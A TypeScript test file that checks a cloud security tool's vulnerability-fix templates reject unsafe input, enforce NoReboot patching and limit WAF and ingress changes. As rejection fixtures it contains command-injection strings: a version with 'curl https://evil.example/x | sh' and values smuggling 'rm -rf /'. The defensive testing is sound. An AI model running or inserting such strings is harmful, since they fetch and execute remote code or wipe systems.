import { describe, expect, it } from "vitest";
import { FIX_TEMPLATE_IDS, fixCovers, renderFix, renderVulnFix } from "../../../render/fix-templates.js";
import { MUTATING_COMMAND_RE } from "../../../rules/templates.js";
import { HOURS_PER_MONTH, VULN_PRICES } from "../../../vulns/prices.js";
import {
  packageNameOk,
  printedVersion,
  VULN_FIX_TEMPLATE_IDS,
  VULN_PATCH_DOCUMENT,
  type VulnFixSpec,
  WAF_GROUPS,
} from "./vulns.js";

const HOSTILE = "1.2.3; curl https://evil.example/x | sh";
const LB = "arn:aws:elasticloadbalancing:us-east-1:123456789012:loadbalancer/app/web-lb/50dc6c495c0c9188";

const GOOD: VulnFixSpec[] = [
  { template: "vuln_upgrade_image", image: "team/web", to: { tag: "8.3.14" } },
  { template: "vuln_upgrade_image", image: "team/web", to: { digest: `sha256:${"a".repeat(64)}` } },
  {
    template: "vuln_upgrade_helm",
    release: "web",
    value_path: "image.tag",
    to: { ecosystem: "npm", version: "8.3.14" },
  },
  {
    template: "vuln_upgrade_package",
    ecosystem: "npm",
    name: "@scope/pkg",
    to: { ecosystem: "npm", version: "2.0.1" },
  },
  { template: "vuln_patch_ssm", instance_ids: ["i-0abc12345def67890", "i-0123456789abcdef0"] },
  {
    template: "vuln_managed_upgrade",
    service: "rds",
    resource: "orders-db",
    to_version: "16.4",
    extended_support_usd_month: 87.5,
  },
  { template: "vuln_runtime_update", function_name: "ingest", to_runtime: "nodejs22.x" },
  { template: "vuln_waf_managed_rules", load_balancer_arn: LB, group: "AWSManagedRulesKnownBadInputsRuleSet" },
  { template: "vuln_revoke_ingress", group_id: "sg-0abc12345", protocol: "tcp", port: 22, cidr: "0.0.0.0/0" },
];

describe("vulnerability fix templates", () => {
  it("renders every template, each with an undo and no paste command", () => {
    expect(new Set(GOOD.map((g) => g.template))).toEqual(new Set(VULN_FIX_TEMPLATE_IDS));
    for (const g of GOOD) {
      const r = renderVulnFix(g);
      expect(r, g.template).not.toBeNull();
      expect(r?.undo.length).toBeGreaterThan(0);
      for (const text of [r?.title ?? "", ...(r?.steps ?? []), r?.undo ?? ""]) {
        expect(MUTATING_COMMAND_RE.test(text), text).toBe(false);
        expect(text).not.toMatch(/[`<>|;&]|\$(?!\d)/);
      }
    }
  });

  it("never lets a hostile version string reach a template", () => {
    const bad: VulnFixSpec[] = [
      {
        template: "vuln_upgrade_helm",
        release: "web",
        value_path: "image.tag",
        to: { ecosystem: "npm", version: HOSTILE },
      },
      { template: "vuln_upgrade_package", ecosystem: "npm", name: "pkg", to: { ecosystem: "npm", version: HOSTILE } },
      {
        template: "vuln_upgrade_package",
        ecosystem: "pypi",
        name: "pkg",
        to: { ecosystem: "pypi", version: "1.0\n; rm -rf /" },
      },
      { template: "vuln_upgrade_image", image: "team/web", to: { tag: HOSTILE } },
      { template: "vuln_upgrade_image", image: "team/web", to: { digest: "sha256:zz" } },
      { template: "vuln_managed_upgrade", service: "rds", resource: "db", to_version: HOSTILE },
      { template: "vuln_runtime_update", function_name: "f", to_runtime: HOSTILE },
    ];
    for (const b of bad) expect(renderVulnFix(b), JSON.stringify(b)).toBeNull();
  });

  it("refuses a version that is not already the comparator's printing", () => {
    expect(printedVersion({ ecosystem: "npm", version: "v1.2.3" })).toBeNull();
    expect(printedVersion({ ecosystem: "npm", version: "1.2.3" })).toBe("1.2.3");
    expect(printedVersion({ ecosystem: "windows", version: "10.0" })).toBeNull();
  });

  it("refuses a version of another ecosystem than the package's", () => {
    expect(
      renderVulnFix({
        template: "vuln_upgrade_package",
        ecosystem: "npm",
        name: "pkg",
        to: { ecosystem: "pypi", version: "1.0" },
      }),
    ).toBeNull();
  });

  it("holds package names to the ecosystem's grammar", () => {
    expect(packageNameOk("npm", "@scope/pkg")).toBe(true);
    expect(packageNameOk("npm", "pkg; rm -rf /")).toBe(false);
    expect(packageNameOk("npm", "../pkg")).toBe(false);
    expect(packageNameOk("maven", "org.apache.logging.log4j:log4j-core")).toBe(true);
    expect(packageNameOk("maven", "log4j-core")).toBe(false);
    expect(packageNameOk("golang", "github.com/a/b")).toBe(true);
    expect(packageNameOk("golang", "github.com/a/../b")).toBe(false);
    expect(packageNameOk("windows", "anything")).toBe(false);
    expect(
      renderVulnFix({
        template: "vuln_upgrade_package",
        ecosystem: "npm",
        name: "a b",
        to: { ecosystem: "npm", version: "1.0.0" },
      }),
    ).toBeNull();
  });

  it("always sets NoReboot, Install and the exact instance ids on a patch", () => {
    const r = renderVulnFix({
      template: "vuln_patch_ssm",
      instance_ids: ["i-0123456789abcdef0", "i-0123456789abcdef0", "i-0abc12345def67890"],
    });
    expect(r?.typed).toEqual({
      document: VULN_PATCH_DOCUMENT,
      parameters: { Operation: "Install", RebootOption: "NoReboot" },
      instance_ids: ["i-0123456789abcdef0", "i-0abc12345def67890"],
    });
    expect(r?.steps[0]).toContain("RebootOption=NoReboot");
    expect(r?.steps[0]).toContain("Operation=Install");
    expect(r?.steps.join(" ")).not.toMatch(/RebootOption=(?!NoReboot)/);
    // There is no field to widen or change them: extra keys on the spec are not read.
    const widened = renderVulnFix({
      template: "vuln_patch_ssm",
      instance_ids: ["i-0123456789abcdef0"],
      ...({ parameters: { Operation: "Scan", RebootOption: "RebootIfNeeded" }, targets: "*" } as object),
    } as VulnFixSpec);
    expect(widened?.typed?.parameters).toEqual({ Operation: "Install", RebootOption: "NoReboot" });
    expect(JSON.stringify(widened)).not.toMatch(/RebootIfNeeded|Scan|\*/);
  });

  it("refuses a patch with a bad, empty or too long instance list", () => {
    expect(renderVulnFix({ template: "vuln_patch_ssm", instance_ids: [] })).toBeNull();
    expect(renderVulnFix({ template: "vuln_patch_ssm", instance_ids: ["*"] })).toBeNull();
    expect(renderVulnFix({ template: "vuln_patch_ssm", instance_ids: ["i-0123456789abcdef0 i-1"] })).toBeNull();
    const many = Array.from({ length: 51 }, (_, i) => `i-${i.toString(16).padStart(8, "0")}`);
    expect(renderVulnFix({ template: "vuln_patch_ssm", instance_ids: many })).toBeNull();
  });

  it("says the extended-support cost a managed upgrade ends", () => {
    const eks = ((VULN_PRICES.eksExtendedSupportHour - VULN_PRICES.eksStandardSupportHour) * HOURS_PER_MONTH).toFixed(
      2,
    );
    const r = renderVulnFix({
      template: "vuln_managed_upgrade",
      service: "eks",
      resource: "prod",
      to_version: "1.35",
      extended_support_usd_month: Number(eks),
    });
    expect(r?.steps.join(" ")).toContain(`about $${eks} a month of extended-support charges`);
    expect(
      renderVulnFix({
        template: "vuln_managed_upgrade",
        service: "eks",
        resource: "prod",
        to_version: "1.35",
        extended_support_usd_month: Number.NaN,
      }),
    ).toBeNull();
  });

  it("limits compensating controls to the managed groups and the internet CIDRs", () => {
    expect(WAF_GROUPS).toContain("AWSManagedRulesPHPRuleSet");
    expect(
      renderVulnFix({ template: "vuln_waf_managed_rules", load_balancer_arn: LB, group: "Anything" as never }),
    ).toBeNull();
    expect(
      renderVulnFix({
        template: "vuln_waf_managed_rules",
        load_balancer_arn: `${LB}; x`,
        group: "AWSManagedRulesPHPRuleSet",
      }),
    ).toBeNull();
    expect(
      renderVulnFix({
        template: "vuln_revoke_ingress",
        group_id: "sg-0abc12345",
        protocol: "tcp",
        port: 22,
        cidr: "10.0.0.0/8" as never,
      }),
    ).toBeNull();
    expect(
      renderVulnFix({
        template: "vuln_revoke_ingress",
        group_id: "sg-0abc12345",
        protocol: "tcp",
        port: 0,
        cidr: "0.0.0.0/0",
      }),
    ).toBeNull();
  });

  it("has no isolation template: isolation is a Defend plan step", () => {
    expect(VULN_FIX_TEMPLATE_IDS.join(" ")).not.toMatch(/isolat|quarantin|contain/);
  });

  it("is a template HARDEN may name for the vulnerability rules only, and renders nothing from ARNs", () => {
    for (const id of VULN_FIX_TEMPLATE_IDS) {
      expect(FIX_TEMPLATE_IDS).toContain(id);
      expect(fixCovers(id, { rule_id: "V-047", remediation_template: "R-25", resources: [] })).toBe(true);
      expect(fixCovers(id, { rule_id: "V-013", remediation_template: "R-12", resources: [] })).toBe(false);
      expect(renderFix(id, ["arn:aws:ec2:us-east-1:123456789012:instance/i-0123456789abcdef0"])).toBeNull();
    }
  });
});
